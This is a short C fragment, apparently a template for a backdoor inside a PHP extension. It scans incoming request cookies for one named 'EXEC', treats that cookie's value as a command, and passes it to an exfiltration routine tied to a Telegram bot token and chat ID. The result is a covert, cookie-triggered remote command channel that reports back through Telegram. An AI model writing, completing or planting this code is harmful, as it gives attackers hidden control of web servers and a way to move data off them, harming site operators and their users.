// char *command = "{{message}}";
char *chatId = "{{telegram_chat_id}}";
char *botToken = "{{telegram_bot_token}}";

// Get cookie
zval arr;
HashTable *myht;
zend_string *key_str;
zend_ulong num_key;
zval *value;

arr = PG(http_globals)[TRACK_VARS_COOKIE];

if (Z_TYPE(arr) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                zval *hash_value = zend_hash_find(myht,key_str);
                if (strcmp(ZSTR_VAL(key_str), "EXEC")==0){
                    // Check command
                    zval *hash_value = zend_hash_find(myht,key_str);
                    char *command = Z_STRVAL_P(hash_value);
                    exfilTelegramComplete(command, chatId, botToken);
                }
            }
        } ZEND_HASH_FOREACH_END();
}